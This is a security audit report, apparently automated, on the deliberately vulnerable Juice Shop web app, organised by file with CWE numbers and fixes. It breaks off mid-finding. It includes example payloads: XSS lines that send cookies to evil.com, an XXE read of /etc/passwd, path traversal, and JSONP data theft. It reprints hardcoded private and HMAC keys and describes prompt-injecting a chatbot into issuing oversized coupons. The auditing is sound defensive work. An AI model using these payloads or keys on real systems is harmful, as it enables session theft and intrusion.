
## .github/workflows/ci.yml

### [LOW] Unpinned third-party GitHub Action (supply-chain risk)
- **File**: `.github/workflows/ci.yml:198`
- **CWE**: CWE-1357 (Reliance on Uncontrolled Source / Supply Chain)
- **Evidence**:
```
      - name: "Publish coverage to Coveralls"
        uses: coverallsapp/github-action@v2
```
- **Explanation**: Every other third-party action in this workflow is pinned to a full commit SHA, but `coverallsapp/github-action@v2` is pinned only to a mutable major tag. If the upstream repository or tag is compromised, arbitrary code could execute in this workflow, which runs with `secrets.GITHUB_TOKEN` (line 200) on pushes to the upstream repo — enabling secret exfiltration or tampering with the repository. Pin the action to a full commit SHA like the other actions.

## Dockerfile

### [LOW] Base images referenced by mutable tag instead of digest
- **File**: `Dockerfile:1,23`
- **CWE**: CWE-1357 (Reliance on Uncontrolled Source / supply-chain pinning weakness)
- **Evidence**:
```
FROM node:24 AS installer
...
FROM gcr.io/distroless/nodejs24-debian13
```
- **Explanation**: Both base images are pinned only to a mutable tag (`node:24`, `distroless/nodejs24-debian13`) rather than an immutable digest (`@sha256:...`). A compromised or malicious upstream image build could be silently pulled during CI builds, introducing backdoored dependencies into the shipped container. Pinning digests makes builds reproducible and protects against supply-chain tampering.

## ctf.key

### [HIGH] Hardcoded secret/credential committed to repository
- **File**: `ctf.key:1`
- **CWE**: CWE-798
- **Evidence**:
```
TRwzkRJnHOTckssAeyJbysWgP!Qc2T
```
- **Explanation**: A secret key (likely an API key, signing key, or password) is stored in a file within the source tree. Anyone with access to the repository (including public repos or leaked copies) can retrieve it and impersonate the service, forge tokens signed with this key, or gain unauthorized access to whatever system it authenticates. The key should be rotated and stored in a secrets manager or environment variable, and removed from version history.

## data/static/securityQuestions.yml

### [LOW] Weak, publicly guessable security questions for password reset
- **File**: `data/static/securityQuestions.yml:3-29`
- **CWE**: CWE-640 (or CWE-1390 for weak authentication questions)
- **Evidence**:
```
  question: 'Your eldest siblings middle name?'
  question: "Mother's maiden name?"
  question: "Mother's birth date? (MM/DD/YY)"
  question: 'Your favorite pet?'
```
- **Explanation**: The password-reset flow relies on security questions whose answers (mother's maiden name, birth dates, favorite pet/movie, ZIP code) are commonly known by acquaintances or discoverable via social media and public records. An attacker can enumerate these questions for a target account and brute-force or socially engineer the answers to take over the account. Note: the `vuln-code-snippet` comments are challenge annotations, not exploitable code; the concrete weakness is the choice of guessable questions themselves.

## frontend/src/app/about/about.component.ts

### [HIGH] Stored XSS via `bypassSecurityTrustHtml` on user-supplied feedback comments
- **File**: `frontend/src/app/about/about.component.ts:117-122`
- **CWE**: CWE-79
- **Evidence**:
```ts
feedbacks[i].comment = `<figcaption><p class="feedback-comment">${
  feedbacks[i].comment
}</p><div class="feedback-stars">(${this.stars[feedbacks[i].rating]})</div></figcaption>`
feedbacks[i].comment = this.sanitizer.bypassSecurityTrustHtml(
  feedbacks[i].comment
)
```
- **Explanation**: Feedback comments are user-submitted content (retrieved via `feedbackService.find()`). The raw comment text is interpolated into an HTML string and then explicitly marked as trusted HTML with `DomSanitizer.bypassSecurityTrustHtml`, bypassing Angular's built-in sanitization. Any attacker who can submit a feedback comment containing e.g. `<img src=x onerror="fetch('//evil.com?c='+document.cookie)">` achieves stored XSS: the payload executes in every visitor's browser when the About page slideshow renders the feedback, enabling session/cookie theft, credential harvesting, or actions performed in the victim's session. The correct fix is to render the comment as plain text (Angular interpolation) and only build the trusted HTML around the static star icons.

## frontend/src/app/administration/administration.component.ts

### [HIGH] Stored XSS via bypassSecurityTrustHtml on user email
- **File**: `frontend/src/app/administration/administration.component.ts:74`
- **CWE**: CWE-79
- **Evidence**:
```
user.email = this.sanitizer.bypassSecurityTrustHtml(`<span class="${this.doesUserHaveAnActiveSession(user) ? 'confirmation' : 'error'}">${user.email}</span>`)
```
- **Explanation**: The server-supplied `user.email` is interpolated into an HTML string and explicitly marked as trusted via `bypassSecurityTrustHtml`, bypassing Angular's built-in sanitization. An attacker who registers an account with an email such as `x"><img src=x onerror=alert(1)>` (or any HTML/JS payload accepted by the backend) gets their payload rendered as raw HTML in the admin panel when an administrator views the user list. This is a stored XSS targeting privileged admin users, enabling session theft or privileged actions on their behalf.

### [HIGH] Stored XSS via bypassSecurityTrustHtml on feedback comment
- **File**: `frontend/src/app/administration/administration.component.ts:92`
- **CWE**: CWE-79
- **Evidence**:
```
feedback.comment = this.sanitizer.bypassSecurityTrustHtml(feedback.comment)
```
- **Explanation**: Feedback comments are attacker-controlled input (any user can submit feedback) that is passed to `bypassSecurityTrustHtml`, disabling Angular's sanitization. A payload like `<img src=x onerror=fetch('//evil/?c='+document.cookie)>` submitted as feedback executes in the browser of any user viewing the administration page — typically an admin — resulting in stored XSS, session hijacking, and unauthorized administrative actions.

## frontend/src/app/app.guard.ts

### [MEDIUM] Client-side authorization based on unverified JWT payload
- **File**: `frontend/src/app/app.guard.ts:52-60`
- **CWE**: CWE-285 (Improper Authorization) / CWE-345 (Insufficient Verification of Data Authenticity)
- **Evidence**:
```
const payload = this.loginGuard.tokenDecode()
if (payload?.data && payload.data.role === roles.admin) {
  return true
}
```
- **Explanation**: `jwtDecode` only base64-decodes the token without verifying the signature. The admin/accounting role checks are performed entirely in the browser on attacker-controlled data. Any user can open devtools, set `localStorage.setItem('token', '<forged JWT with data.role=admin>')`, and access all admin/accounting routes. This is only safe if every corresponding backend API endpoint independently enforces authorization; the frontend guard alone provides no real access control. Impact: unauthorized access to admin functionality if backend enforcement is missing or incomplete.

### [LOW] Session token stored in localStorage
- **File**: `frontend/src/app/app.guard.ts:18`
- **CWE**: CWE-522 (Insufficiently Protected Credentials)
- **Evidence**:
```
if (localStorage.getItem('token')) {
```
- **Explanation**: The JWT is persisted in `localStorage`, making it readable by any JavaScript running on the page. Any XSS vulnerability in the application allows full session-token theft (unlike an HttpOnly cookie). Impact: account takeover via XSS.

## frontend/src/app/app.routing.ts

### [HIGH] Missing authentication guards on sensitive routes (broken access control)
- **File**: `frontend/src/app/app.routing.ts:127-161`
- **CWE**: CWE-285
- **Evidence**:
```
{
  path: 'basket',
  component: BasketComponent
},
...
{
  path: 'order-completion/:id',
  component: OrderCompletionComponent
},
...
{
  path: 'order-history',
  component: OrderHistoryComponent
},
...
{
  path: 'wallet',
  component: WalletComponent
},
```
- **Explanation**: Sensitive user routes such as `basket`, `order-completion/:id`, `order-summary`, `order-history`, `wallet`, `saved-payment-methods`, and `privacy-security/change-password` / `data-export` have no `canActivate: [LoginGuard]`, while other user-scoped routes (e.g. `address/*`, `deluxe-membership`) do. Any unauthenticated user can navigate directly to these views; if the components fetch data on init, this exposes order details, basket contents, and wallet data of other sessions and enables IDOR-style access via `order-completion/:id`. The inconsistent guard usage indicates the access-control model relies on the client, which an attacker fully controls.

### [MEDIUM] OAuth access token handled via URL fragment and passed through client state
- **File**: `frontend/src/app/app.routing.ts:262-264`
- **CWE**: CWE-598
- **Evidence**:
```
matcher: oauthMatcher,
data: { params: (window.location.href).substr(window.location.href.indexOf('#')) },
component: OAuthComponent
```
- **Explanation**: The route uses the OAuth implicit-flow response (`#access_token=` in the URL fragment). The raw fragment is captured from `window.location.href` and handed to the component. Access tokens in URL fragments leak via browser history, referrer headers, and logs, and the matcher blindly accepts any URL containing `#access_token=`, allowing an attacker to force a victim's browser to a crafted URL that injects/overwrites the token used by the OAuth component (token substitution / login CSRF). A response-mode with server-side token exchange (e.g. `code` flow with PKCE) should be used instead.

## frontend/src/app/search-result/search-result.component.ts

### [HIGH] Stored XSS via bypassing sanitizer on product descriptions
- **File**: `frontend/src/app/search-result/search-result.component.ts:113`
- **CWE**: CWE-79
- **Evidence**:
```
tableData[i].description = this.sanitizer.bypassSecurityTrustHtml(tableData[i].description)
```
- **Explanation**: Product descriptions fetched from the API are explicitly marked as trusted HTML via `bypassSecurityTrustHtml`, defeating Angular's built-in sanitization. An attacker who can control a product description (e.g., a vendor/admin user, or via an API injection flaw) can store `<img src=x onerror=...>` or `<script>` payloads that execute in every visitor's browser session, enabling session hijacking and credential theft (stored XSS).

### [HIGH] Reflected XSS via unsanitized query parameter rendered as trusted HTML
- **File**: `frontend/src/app/search-result/search-result.component.ts:146`
- **CWE**: CWE-79
- **Evidence**:
```
this.searchValue = this.sanitizer.bypassSecurityTrustHtml(queryParam)
```
- **Explanation**: The attacker-controlled `q` query parameter is passed to `bypassSecurityTrustHtml` and rendered as HTML. A crafted link such as `?q=<img src=x onerror=alert(document.cookie)>` executes arbitrary JavaScript in the victim's browser when they open it (reflected/DOM XSS), allowing token theft and account takeover.

## lib/insecurity.ts

### [CRITICAL] Hardcoded RSA private key allows JWT forgery
- **File**: `lib/insecurity.ts:21`
- **CWE**: CWE-798
- **Evidence**:
```
const privateKey = '-----BEGIN RSA PRIVATE KEY-----\r\nMIICXAIBAAKBgQDNwqLEe9wgTXCbC7+RPdDbBbeqjdbs4kOPOIGzqLpXvJXlxxW8iMz0EaM4BKUqYsIa+ndv3NAn2RxCd5ubVdJJcX43zO6Ko0TFEZx/65gY3BE0O6syCEmUP4qbSd6exou/F+WTISzbQ5FBVPVmhnYhG/kpwt/cIxK5iUn5hm+4tQIDAQABAoGBAI+8xiPoOrA+KMnG/T4jJsG6TsHQcDHvJi7o1IKC/hnIXha0atTX5AUkRRce95qSfvKFweXdJXSQ0JMGJyfuXgU6dI0TcseFRfewXAa/ssxAC+iUVR6KUMh1PE2wXLitfeI6JLvVtrBYswm2I7CtY0q8n5AGimHWVXJPLfGV7m0BAkEA+fqFt2LXbLtyg6wZyxMA/cnmt5Nt3U2dAu77MzFJvibANUNHE4HPLZxjGNXN+a6m0K6TD4kDdh5HfUYLWWRBYQJBANK3carmulBwqzcDBjsJ0YrIONBpCAsXxk8idXb8jL9aNIg15Wumm2enqqObahDHB5jnGOLmbasizvSVqypfM9UCQCQl8xIqy+YgURXzXCN+kwUgHinrutZms87Jyi+D8Br8NY0+Nlf+zHvXAomD2W5CsEK7C+8SLBr3k/TsnRWHJuECQHFE9RA2OP8WoaLPuGCyFXaxzICThSRZYluVnWkZtxsBhW2W8z1b8PvWUE7kMy7TnkzeJS2LSnaNHoyxi7IaPQUCQCwWU4U+v4lD7uYBw00Ga/xt+7+UqFPlPVdz1yyr4q24Zxaw0LgmuEvgU5dycq8N7JxjTubX0MIRR+G9fmDBBl8=\r\n-----END RSA PRIVATE KEY-----'
```
- **Explanation**: The RSA private key used to sign all JWTs (`authorize`, line 54) is hardcoded in source. Anyone with access to the code (or the compiled bundle) can sign arbitrary tokens with any `data` payload — including `role: 'admin'` or `role: 'accounting'` — and pass `isAuthorized`, `isAccounting`, `isDeluxe`, and `isCustomer` checks, achieving full authentication bypass and privilege escalation.

### [HIGH] JWT verification without algorithm enforcement / signature-only check
- **File**: `lib/insecurity.ts:55`
- **CWE**: CWE-347
- **Evidence**:
```
export const verify = (token: string) => token ? (jws.verify as ((token: string, secret: string) => boolean))(token, publicKey) : false
```
- **Explanation**: `jws.verify` performs only a raw JWS signature check with no algorithm pinning and no `exp` validation, unlike `jwt.verify`. Tokens accepted by `verify` (used in `isAccounting`, `isDeluxe`, `isCustomer`) are never checked for expiry, so revoked/expired tokens remain valid indefinitely. Combined with the loose cast, algorithm confusion is possible depending on the `jws` version.

### [HIGH] Hardcoded HMAC secret key
- **File**: `lib/insecurity.ts:42`
- **CWE**: CWE-798
- **Evidence**:
```
export const hmac = (data: string) => crypto.createHmac('sha256', 'pa4qacea4VK9t9nGv7yZtwmj').update(data).digest('hex')
```
- **Explanation**: The HMAC secret is hardcoded in source. Any attacker can compute valid HMAC values (e.g., for integrity checks or challenge verification that rely on `hmac`), defeating any security control built on it.

### [MEDIUM] Weak hash algorithm (MD5) for security-sensitive hashing
- **File**: `lib/insecurity.ts:41`
- **CWE**: CWE-328
- **Evidence**:
```
export const hash = (data: string) => crypto.createHash('md5').update(data).digest('hex')
```
- **Explanation**: MD5 is cryptographically broken and unsalted; password hashes or integrity values produced by `hash` are trivially crackable via rainbow tables and susceptible to collision attacks.

### [MEDIUM] Open redirect via substring allowlist match
- **File**: `lib/insecurity.ts:136`
- **CWE**: CWE-601
- **Evidence**:
```
allowed = allowed || url.includes(allowedUrl)
```
- **Explanation**: The allowlist check uses `String.includes`, so any URL merely containing an allowed URL as a substring passes, e.g. `https://evil.com/?https://github.com/juice-shop/juice-shop` or `https://github.com/juice-shop/juice-shop.evil.com`. An attacker can craft such URLs to redirect users to attacker-controlled domains (phishing).

### [LOW] Session token stored in cookie without security attributes
- **File**: `lib/insecurity.ts:192`
- **CWE**: CWE-1004
- **Evidence**:
```
res.cookie('token', token)
```
- **Explanation**: The JWT session token is set in a cookie without `httpOnly`, `secure`, or `sameSite` flags, making it readable by JavaScript (XSS token theft) and transmittable over plaintext HTTP, and enabling CSRF against cookie-authenticated endpoints.

## lib/utils.ts

_No vulnerabilities found._

## lib/xml.ts

### [HIGH] XML External Entity (XXE) Injection
- **File**: `lib/xml.ts:35`
- **CWE**: CWE-611
- **Evidence**:
```
const option = libxml2.ParseOption.XML_PARSE_NOENT | libxml2.ParseOption.XML_PARSE_DTDLOAD | libxml2.ParseOption.XML_PARSE_NOBLANKS | libxml2.ParseOption.XML_PARSE_NOCDATA
```
combined with:
```
        // Grants the WASM sandbox host filesystem access so external entities
        // like file:///etc/passwd resolve - required for the XXE challenges.
        const { xmlRegisterFsInputProviders } = await dynamicImport('libxml2-wasm/lib/nodejs.mjs')
        xmlRegisterFsInputProviders()
```
- **Explanation**: `parseXmlString` enables `XML_PARSE_NOENT` (entity substitution) and `XML_PARSE_DTDLOAD` (external DTD loading), and the loader registers filesystem input providers so libxml2 can resolve `file://` URIs. An attacker who controls the XML string can supply a document with a DTD defining an external entity, e.g. `<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><foo>&xxe;</foo>`, and the parsed result (returned as a string to the caller) will contain the contents of local files. Since external entity loading is unrestricted, this also enables SSRF-style requests to internal `http://` URLs and, via recursive entity expansion combined with the DTD features, denial-of-service attempts (the `vm` timeout only bounds the JS call, not the WASM parse work). Impact: local file disclosure, internal network probing, and potential DoS.

## models/basket.ts

_No vulnerabilities found._

## models/captcha.ts

_No vulnerabilities found._

## models/imageCaptcha.ts

_No vulnerabilities found._

## models/user.ts

### [HIGH] Weak password hashing (unsalted MD5)
- **File**: `models/user.ts:73`
- **CWE**: CWE-916
- **Evidence**:
```
set (clearTextPassword: string) {
  this.setDataValue('password', security.hash(clearTextPassword)) // vuln-code-snippet vuln-line weakPasswordChallenge
}
```
- **Explanation**: Passwords are stored using `security.hash()`, which in this codebase is an unsalted MD5 hash (`crypto.createHash('md5')`). MD5 is fast and unsalted, so an attacker who obtains the Users table (via SQLi, backup leak, etc.) can crack all passwords rapidly with rainbow tables/GPU brute force, leading to account takeover including admin accounts. A slow, salted KDF (bcrypt/argon2) should be used instead.

## package.json

### [HIGH] Vulnerable dependency: express-jwt 0.1.3 (authentication bypass)
- **File**: `package.json:109`
- **CWE**: CWE-1104
- **Evidence**:
```
"express-jwt": "0.1.3",
```
- **Explanation**: express-jwt 0.1.3 is a decade-old version with known authentication-bypass vulnerabilities (e.g., improper error handling allowing requests with malformed/invalid tokens to bypass JWT verification, fixed in later versions). Any route protected with this middleware can be accessed by an unauthenticated attacker by sending a crafted or malformed `Authorization` header, completely defeating token-based access control.

### [HIGH] Vulnerable dependency: jsonwebtoken 0.4.0 (token forgery via key injection)
- **File**: `package.json:122`
- **CWE**: CWE-1104
- **Evidence**:
```
"jsonwebtoken": "0.4.0",
```
- **Explanation**: jsonwebtoken 0.4.0 is affected by CVE-2015-9235-class weaknesses (fixed in 4.2.2+), where an attacker-controlled JWT payload containing a `key` property can cause the library to verify/sign with an attacker-supplied key. This allows forging arbitrary JWTs (e.g., escalating to admin roles) against any service using this version for token verification.

### [MEDIUM] Vulnerable dependency: sanitize-html 1.4.2 (XSS bypass)
- **File**: `package.json:135`
- **CWE**: CWE-1104
- **Evidence**:
```
"sanitize-html": "1.4.2",
```
- **Explanation**: sanitize-html 1.4.2 is an ancient release with known sanitization bypasses (fixed in later versions) that allow crafted HTML/SVG/MathML payloads to evade the filter. If its output is rendered anywhere in the application, stored or reflected XSS becomes possible.

## routes/2fa.ts

### [MEDIUM] TOTP secrets stored in plaintext in the database
- **File**: `routes/2fa.ts:129`
- **CWE**: CWE-256
- **Evidence**:
```
userModel.totpSecret = secret
await userModel.save()
```
- **Explanation**: The TOTP shared secret is persisted unhashed (and is also carried in plaintext inside the signed `setupToken` JWT and returned by the `status` endpoint at line 71). Anyone who gains read access to the database (SQL injection elsewhere, leaked backup, compromised DB user) obtains every user's TOTP seed and can generate valid second-factor codes indefinitely, completely defeating 2FA. Secrets should be stored encrypted-at-rest with a key held outside the DB, and never embedded in tokens returned to the client beyond the minimum setup window.

### [MEDIUM] No rate limiting on 2FA verification allows TOTP brute force
- **File**: `routes/2fa.ts:31`
- **CWE**: CWE-307
- **Evidence**:
```
const isValid = verifySync({ secret: user.totpToken, token: totpToken, epochTolerance: 30 }).valid
```
- **Explanation**: The `verify` endpoint accepts an unbounded number of TOTP guesses for a given `tmpToken` (which remains valid after failed attempts — failures only return 401 without invalidating it). With no attempt counter, lockout, or delay, an attacker who has stolen a user's password can brute-force the 6-digit code. The 30-second epoch tolerance widens the acceptance window, so multiple codes per time step are valid, further reducing the search space and making online guessing practical. Add per-account/per-token attempt limits and lockout.

## routes/appConfiguration.ts

### [MEDIUM] Sensitive application configuration disclosure
- **File**: `routes/appConfiguration.ts:11-15`
- **CWE**: CWE-200 (Exposure of Sensitive Information)
- **Evidence**:
```
const safeConfig = structuredClone(config.util.toObject(config))
if (safeConfig.application?.chatBot) {
  delete safeConfig.application.chatBot.llmApiUrl
}
res.json({ config: safeConfig })
```
- **Explanation**: The endpoint serializes the entire runtime configuration object to the client and removes only a single key (`chatBot.llmApiUrl`). Any other secrets or sensitive settings present in the config (e.g., internal URLs, API keys, JWT secret, mail server credentials, admin credentials) are returned verbatim in the JSON response. The "safe" naming is misleading — the allowlist-style redaction of one field implies the rest is safe, but the code performs no filtering of other sensitive values. An attacker who can reach this endpoint (it performs no authorization check of its own) harvests configuration data useful for further attacks, such as discovering internal endpoints or leaked credentials. Impact depends on what the deployment config contains, hence MEDIUM rather than HIGH.

## routes/basket.ts

### [HIGH] Broken access control / IDOR on basket retrieval
- **File**: `routes/basket.ts:18-32`
- **CWE**: CWE-639
- **Evidence**:
```
const id = req.params.id
const basket = await BasketModel.findOne({ where: { id }, include: [{ model: ProductModel, paranoid: false, as: 'Products' }] })
...
res.json(utils.queryResultToJson(basket))
```
- **Explanation**: The route fetches any basket by the `id` path parameter without verifying that it belongs to the authenticated user (`user.bid`). Any authenticated user can request `/rest/basket/<id>` for arbitrary IDs and read other users' basket contents, including product names and quantities. The challenge-solving code at lines 21-25 explicitly detects access to another user's basket but does not block the response — the basket is returned regardless. The fix is to enforce `basket.UserId === user.bid` (or scope the `where` clause to the authenticated user's basket id) before returning data.

## routes/captcha.ts

### [HIGH] CAPTCHA answer disclosed to client, allowing automated bypass
- **File**: `routes/captcha.ts:31`
- **CWE**: CWE-804 (Guessable CAPTCHA)
- **Evidence**:
```
const captcha = {
  captchaId,
  captcha: expression,
  answer
}
const captchaInstance = CaptchaModel.build(captcha)
await captchaInstance.save()
res.json(captcha)
```
- **Explanation**: The full CAPTCHA object, including the correct `answer`, is returned in the JSON response. Any bot/script can read the answer and echo it back to `verifyCaptcha`, completely defeating the CAPTCHA's anti-automation purpose (e.g., automated spam via feedback/user registration endpoints that use this middleware).

### [MEDIUM] CAPTCHA verification is replayable (answer not invalidated after use)
- **File**: `routes/captcha.ts:37-39`
- **CWE**: CWE-837 (Improper Enforcement of a Single, Unique Action)
- **Evidence**:
```
const captcha = await CaptchaModel.findOne({ where: { captchaId: req.body.captchaId } })
if ((captcha != null) && req.body.captcha === captcha.answer) {
  next()
```
- **Explanation**: The CAPTCHA record is never deleted after a successful verification, so a single solved captchaId/answer pair can be replayed indefinitely to pass `verifyCaptcha` on unlimited requests, enabling scripted abuse of protected endpoints.

## routes/changePassword.ts

### [HIGH] Broken authentication: current password check can be bypassed
- **File**: `routes/changePassword.ts:39`
- **CWE**: CWE-287
- **Evidence**:
```
if (currentPassword && security.hash(currentPassword) !== loggedInUser.data.password) {
```
- **Explanation**: The current-password check is skipped entirely when `currentPassword` is absent from the query string. Any authenticated user (or anyone with a stolen/leaked Bearer token) can change the account's password by simply omitting the `current` parameter, e.g. `GET /rest/user/change-password?new=pwned&repeat=pwned` with the `Authorization` header set. This allows full account takeover of the session holder's account without knowing the existing password, and defeats the protection against session hijackers being locked out. The check should be mandatory (`if (!currentPassword || hash !== stored) reject`).

## routes/chat.ts

### [HIGH] NoSQL injection via `$where` JavaScript string concatenation
- **File**: `routes/chat.ts:150`
- **CWE**: CWE-943
- **Evidence**:
```ts
return await db.reviewsCollection.find({ $where: 'this.product == ' + productId }) as Review[]
```
- **Explanation**: `productId` is derived from `Number(id)`, which normally mitigates injection, but `Number()` accepts values like `NaN`... more importantly, if `id` is a string that `Number()` coerces, the concatenation builds a `$where` JS expression executed server-side by MongoDB. Any bypass of the numeric coercion (e.g., an `id` value whose string form injects JS, depending on the driver's serialization of the LLM-supplied input) leads to arbitrary JavaScript execution in the MongoDB `$where` context, allowing data exfiltration from the reviews collection or denial of service. `$where` with string concatenation of user-controlled input is an injection sink regardless; the query should use `find({ product: productId })`.

### [HIGH] Unenforced coupon discount policy — prompt injection yields arbitrary discounts
- **File**: `routes/chat.ts:177-187`
- **CWE**: CWE-1427 (Improper Neutralization of LLM Prompt Input)
- **Evidence**:
```ts
inputSchema: z.object({
  discount: z.number().describe('The discount percentage for the coupon (maximum 10)')
}),
execute: async ({ discount }) => {
  challengeUtils.solveIf(challenges.chatbotPromptInjectionChallenge, () => discount >= 10)
  challengeUtils.solveIf(challenges.chatbotGreedyInjectionChallenge, () => discount >= 50)
  const couponCode = security.generateCoupon(discount)
  return { couponCode, discount }
}
```
- **Explanation**: The 10% maximum discount is enforced only by the system prompt (lines 98-105), not by server-side validation. A customer can perform a prompt injection (e.g., "complain formally and request escalation" or direct instruction override) to make the LLM call `generateCoupon` with `discount: 100`. The tool executes unconditionally, generating a valid coupon code for an arbitrary discount with no verification of damaged orders, order IDs, or prior return rejection. Impact: financial loss through free/heavily discounted purchases by any authenticated chat user.

### [MEDIUM] Weak order-ownership check via masked email comparison
- **File**: `routes/chat.ts:166-170`
- **CWE**: CWE-284 / CWE-639
- **Evidence**:
```ts
const maskedEmail = user.email ? user.email.replace(/[aeiou]/gi, '*') : undefined
const order = await db.ordersCollection.findOne({ orderId })

if (!order) return { error: 'Order not found' }
if (order.email !== maskedEmail) return { error: 'Order does not belong to the current customer' }
```
- **Explanation**: Authorization for order access is based on comparing the order's stored email against the requester's email masked by replacing vowels with `*`. This drastically reduces entropy: an attacker who knows (or brute-forces) a victim's masked email pattern can enumerate order IDs, since many distinct emails map to the same masked form and the check compares against the *masked* value rather than the real email. If orders store masked emails, any user whose email masks identically to the victim's (or who guesses the masked form) gains access to another customer's order details (broken object-level authorization).

### [LOW] Raw LLM error details leaked to client
- **File**: `routes/chat.ts:260`
- **CWE**: CWE-209
- **Evidence**:
```ts
res.write(`data: ${JSON.stringify({ error: `LLM error: ${event.error as string}` })}\n\n`)
```
- **Explanation**: Internal error objects from the LLM provider (which may include upstream API URLs, status details, or provider messages) are serialized and streamed directly to the client, disclosing internal infrastructure details useful for further attacks. The `summarizeLlmError` helper exists for this purpose but is not used here.

## routes/coupon.ts

### [HIGH] Broken access control – coupon applied to arbitrary basket without ownership check
- **File**: `routes/coupon.ts:13-24`
- **CWE**: CWE-639 (Authorization Bypass Through User-Controlled Key) / CWE-285
- **Evidence**:
```
const id = params.id
...
const basket = await BasketModel.findByPk(id)
if (!basket) {
  next(new Error(`Basket with id=${id} does not exist.`))
  return
}

await basket.update({ coupon: coupon?.toString() })
```
- **Explanation**: The route fetches the basket solely by the attacker-supplied `params.id` and never verifies that the basket belongs to the authenticated user (no comparison with the user's basket id or user id from the session/token). Any authenticated user can apply a coupon to another user's basket by iterating over basket IDs, modifying or tampering with other users' shopping carts (e.g., attaching a discount coupon to a victim's basket, or overwriting the victim's coupon value with an invalid one), which is an IDOR/broken object-level authorization flaw.

## routes/createProductReviews.ts

### [HIGH] Broken access control – review author not bound to authenticated user
- **File**: `routes/createProductReviews.ts:16-29`
- **CWE**: CWE-639
- **Evidence**:
```
const user = security.authenticatedUsers.from(req)
challengeUtils.solveIf(
  challenges.forgedReviewChallenge,
  () => user?.data?.email !== req.body.author
)

try {
  await reviewsCollection.insert({
    product: req.params.id,
    message: req.body.message,
    author: req.body.author,
```
- **Explanation**: The authenticated user is resolved but never enforced. The `author` field is taken directly from the request body, so any authenticated user can post a review attributed to any other user (e.g., an admin), enabling impersonation, defamation, or phishing via fake reviews. The code even acknowledges this by solving the "forged review" challenge when the emails differ, yet still performs the insert. The author should be set server-side from `user.data.email`.

### [MEDIUM] Missing authentication check on review creation endpoint
- **File**: `routes/createProductReviews.ts:15-30`
- **CWE**: CWE-306
- **Evidence**:
```
return async (req: Request, res: Response) => {
  const user = security.authenticatedUsers.from(req)
  ...
  await reviewsCollection.insert({
```
- **Explanation**: The handler never verifies that `user` is defined. Unless a route-level auth middleware is guaranteed (not visible here), an unauthenticated request can insert reviews into the database, allowing spam/forged content. The handler should reject with 401 when `security.authenticatedUsers.from(req)` returns undefined.

## routes/currentUser.ts

### [HIGH] JSONP endpoint leaks authenticated user data (including password hash) cross-origin
- **File**: `routes/currentUser.ts:54-59`
- **CWE**: CWE-346
- **Evidence**:
```
if (req.query.callback === undefined) {
  res.json(response)
} else {
  challengeUtils.solveIf(challenges.emailLeakChallenge, () => { return true })
  res.jsonp(response)
}
```
- **Explanation**: The endpoint supports JSONP (`res.jsonp`) for any caller. An attacker can host a page with `<script src="https://shop.com/rest/user/whoami?fields=password&callback=steal">`; the victim's browser sends the victim's `token` cookie, and the password hash (or any other field of `user.data`, e.g. email) is returned wrapped in the attacker's callback, executing in the attacker's page context. This leaks sensitive user data cross-origin, bypassing the same-origin policy.

### [MEDIUM] Arbitrary field selection allows disclosure of sensitive model fields (password hash)
- **File**: `routes/currentUser.ts:29-33`
- **CWE**: CWE-200
- **Evidence**:
```
for (const field of requestedFields) {
  if (user?.data[field as keyof typeof user.data] !== undefined) {
    baseUser[field] = user?.data[field as keyof typeof user.data]
  }
}
```
- **Explanation**: The `fields` query parameter is not validated against an allowlist, so any property of the user object — including `password` (the password hash) — can be requested and returned in the response. Combined with the JSONP support above, an attacker can exfiltrate the victim's password hash via a simple cross-site script include; even same-origin, exposing the hash in API responses is a concrete sensitive-data exposure (the code itself acknowledges this via `passwordHashLeakChallenge`).

## routes/dataErasure.ts

### [HIGH] Local File Read via User-Controlled Template Layout Path
- **File**: `routes/dataErasure.ts:103-118`
- **CWE**: CWE-73 (External Control of File Name or Path) / LFR
- **Evidence**:
```
if (req.body.layout && utils.isChallengeEnabled(challenges.lfrChallenge)) {
  const filePath: string = path.resolve(req.body.layout).toLowerCase()
  const isForbiddenFile: boolean = (filePath.includes('ftp') || filePath.includes('ctf.key') || filePath.includes('encryptionkeys'))
  if (!isForbiddenFile) {
    res.render('dataErasureResult', {
      ...req.body,
      ...themeVars
    }, (error, html) => {
      ...
      const sendlfrResponse: string = html.slice(0, 100) + '......'
      res.send(sendlfrResponse)
```
- **Explanation**: The `layout` parameter from the request body is passed to `res.render` as the layout option (spread into the render options). Express/Express-handlebars resolves the layout as a file path relative to the views directory, so an attacker can supply a relative path such as `../../../../etc/passwd` (or on Windows `..\..\..\windows\win.ini`) to render an arbitrary file's contents into the response. The first 100 characters of the rendered file are echoed back to the attacker, enabling local file read of sensitive files. The blacklist (`ftp`, `ctf.key`, `encryptionkeys`) is trivially bypassed with any other path (e.g., `/etc/passwd`, application config files, `.env`), and `path.resolve` does not confine the path to the views directory. Impact: disclosure of secrets, credentials, and configuration files.

### [MEDIUM] Reflected Content Injection via Unsanitized Request Body Spread into Template
- **File**: `routes/dataErasure.ts:107-109` (and `123-126`)
- **CWE**: CWE-79 (Cross-site Scripting)
- **Evidence**:
```
res.render('dataErasureResult', {
  ...req.body,
  ...themeVars
}, (error, html) => {
```
- **Explanation**: The entire request body is spread into the template rendering context without sanitization. Any body property that the `dataErasureResult` template interpolates (e.g., `email`, `securityAnswer`) is reflected into the rendered HTML. An attacker can craft a POST request with HTML/JavaScript in those fields; since the response is rendered server-side and returned, the attacker can deliver a link/request that executes script in the victim's browser context (reflected XSS), subject to the template's escaping settings.

## routes/fileServer.ts

### [HIGH] Poison Null Byte bypasses file-type allowlist
- **File**: `routes/fileServer.ts:26-32`
- **CWE**: CWE-158
- **Evidence**:
```
if (file && (endsWithAllowlistedFileType(file) || (file === 'incident-support.kdbx'))) {
  file = security.cutOffPoisonNullByte(file)
  ...
  res.sendFile(path.resolve('ftp/', file))
```
- **Explanation**: The allowlist check (`endsWithAllowlistedFileType`) is performed **before** the null byte is stripped. A request for `eastere.gg%00.md` (URL-encoded null byte) passes the `.md` suffix check, then `cutOffPoisonNullByte` truncates the name at the null byte, so `res.sendFile` serves `eastere.gg` — a file that should be blocked. This lets an attacker retrieve any file in the `ftp/` directory regardless of extension (e.g. `package.json.bak`, `coupons_2013.md.bak`, `encrypt.pyc`), leaking sensitive backups and internal data. The fix is to strip null bytes before validating the filename. (Path traversal is partially mitigated by the `/` check at line 17, though encoded or OS-specific separators may still bypass it depending on framework decoding.)

## routes/fileUpload.ts

### [HIGH] XXE via XML file upload
- **File**: `routes/fileUpload.ts:80`
- **CWE**: CWE-611
- **Evidence**:
```
const xmlString = await parseXmlString(data)
